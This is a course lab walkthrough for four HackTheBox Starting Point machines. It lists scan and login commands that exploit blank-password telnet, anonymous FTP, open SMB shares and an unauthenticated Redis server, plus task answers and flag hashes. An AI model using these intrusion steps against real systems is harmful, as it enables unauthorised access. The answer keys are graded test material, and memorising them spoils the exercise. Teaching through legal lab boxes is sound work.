# Lab 11 — HTB Starting Point (Tier 0) Walkthrough

**Course:** CS-353 Information Security · **Class:** BSCS15-2K25D
Machines: **Meow** (Telnet) → **Fawn** (FTP) → **Dancing** (SMB) → **Redeemer** (Redis)

> How to use this: for each machine, click **Spawn Machine** on HTB, copy the target IP it
> gives you (shown below as `TARGET_IP`), run the commands in order, and **screenshot the
> terminal output + the "Machine Pwned" popup that shows your username and the date**
> (don't crop it — the lab explicitly says so).

---

## 0. One-time setup

1. Sign up at https://app.hackthebox.com using your **SEECS email**.
2. Go to **Starting Point** → start the Meow machine. Choose **Pwnbox** (browser-based Kali,
   easiest — no VPN needed) OR connect with the VPN:
   - Download the `.ovpn` file (Starting Point → Connect → download pack).
   - Connect: `sudo openvpn starting_point_<user>.ovpn` and leave that terminal running.
3. Each machine: click **Spawn Machine**, wait for the IP, then `ping` it to confirm you're connected.

---

## 1. MEOW  (Telnet) — 8 tasks

**Commands:**
```bash
ping -c 4 TARGET_IP            # confirm connectivity
nmap -sC -sV TARGET_IP         # scan — you'll see 23/tcp open telnet
telnet TARGET_IP               # connect
# at login prompt:  type  root   and press Enter (blank password)
# then:
ls
cat flag.txt
```

**Task answers:**
| # | Question | Answer |
|---|----------|--------|
| 1 | What does VM stand for? | `Virtual Machine` |
| 2 | Tool to issue commands via command line? | `terminal` |
| 3 | Service for the VPN connection into HTB? | `OpenVPN` |
| 4 | Tool to test connection with an ICMP echo request? | `ping` |
| 5 | Most common tool for finding open ports? | `nmap` |
| 6 | Service identified on port 23/tcp? | `telnet` |
| 7 | Username that logs in over telnet with blank password? | `root` |
| 8 | **Root flag** | `b40abdfe23665f766f9c61ecba8a4c19` |

---

## 2. FAWN  (FTP) — 12 tasks

**Commands:**
```bash
nmap -sC -sV TARGET_IP         # 21/tcp open ftp — vsftpd 3.0.3
ftp TARGET_IP
# Name:      anonymous
# Password:  (just press Enter)
ls
get flag.txt
exit
cat flag.txt
```

**Task answers:**
| # | Question | Answer |
|---|----------|--------|
| 1 | FTP stands for? | `File Transfer Protocol` |
| 2 | Communication model FTP uses? | `client-server` |
| 3 | A popular GUI FTP program? | `FileZilla` |
| 4 | Port FTP usually listens on? | `21` |
| 5 | Acronym for the secure version of FTP? | `FTPS` |
| 6 | Command to send an ICMP echo request? | `ping` |
| 7 | FTP version from your scan? | `vsftpd 3.0.3` |
| 8 | OS type running on the target? | `Unix` |
| 9 | Command for connecting to FTP? | `ftp` |
| 10 | Username to log in without credentials? | `anonymous` |
| 11 | Response code for the anonymous login? | `230` |
| 12 | Other command (besides `dir`) to list files? | `ls` |
| — | **Root flag** | `035db21c881520061c53e0536e44f815` |

---

## 3. DANCING  (SMB) — 8 tasks

**Commands:**
```bash
nmap -sC -sV TARGET_IP                 # 445/tcp open microsoft-ds
smbclient -L TARGET_IP                 # list shares (press Enter at password)
smbclient //TARGET_IP/WorkShares       # connect (press Enter at password)
# inside the smb> prompt:
ls
cd james.p
ls
get flag.txt
exit
cat flag.txt
```

**Task answers:**
| # | Question | Answer |
|---|----------|--------|
| 1 | SMB stands for? | `Server Message Block` |
| 2 | Port SMB operates on? | `445` |
| 3 | Network communication model SMB uses? | `client-server` |
| 4 | Service name for port 445 in nmap? | `microsoft-ds` |
| 5 | Flag/switch with smbclient to list shares? | `-L` |
| 6 | How many shares are on Dancing? | `4` |
| 7 | Name of the share we can access? | `WorkShares` |
| 8 | **Root flag** | `5f61c10dffbc77a704d76016a22f1664` |

> The flag is inside `WorkShares/james.p/flag.txt`.

---

## 4. REDEEMER  (Redis) — 11 tasks

**Commands:**
```bash
nmap -sC -sV -p- --min-rate 1000 TARGET_IP   # 6379/tcp open redis 5.0.7
redis-cli -h TARGET_IP
# inside redis prompt:
info
select 0
keys *
get flag
```
If `redis-cli` isn't installed: `sudo apt install redis-tools -y`

**Task answers:**
| # | Question | Answer |
|---|----------|--------|
| 1 | Which TCP port is open? | `6379` |
| 2 | Service running on that port? | `redis` |
| 3 | What type of database is Redis? | `In-memory Database` |
| 4 | Command-line utility to interact with Redis? | `redis-cli` |
| 5 | Flag used to specify the hostname? | `-h` |
| 6 | Command to get info/statistics about the server? | `info` |
| 7 | Version of the Redis server? | `5.0.7` |
| 8 | Command to select the desired database? | `select` |
| 9 | How many keys in database index 0? | `4` |
| 10 | Command to obtain all keys in a database? | `keys *` |
| 11 | **Root flag** | `03e1d2b376c37ab3f5319922053953eb` |

> The flag is stored in a key — after `keys *` you'll see a `flag` key; `get flag` prints it.

---

## 5. Report / deliverable checklist

For **each** of the 4 machines, your report needs:
- [ ] Screenshot of the `nmap` scan output
- [ ] Screenshot of the connection + flag being read (`cat flag.txt` / `get flag`)
- [ ] Screenshot of the HTB **"Machine Pwned!"** popup — **must show your username and
      completion date, uncropped**
- [ ] The task answers (table above) filled into the HTB Starting Point questions

Then: save the document as **`<YourName>_<RegNo>_Lab11.pdf`** and upload to LMS before the deadline.

> ⚠️ The flags above are the standard static Starting Point flags, but **read the flag off the
> box yourself** anyway — you need the screenshot of it on your own instance regardless, and it
> confirms nothing rotated.
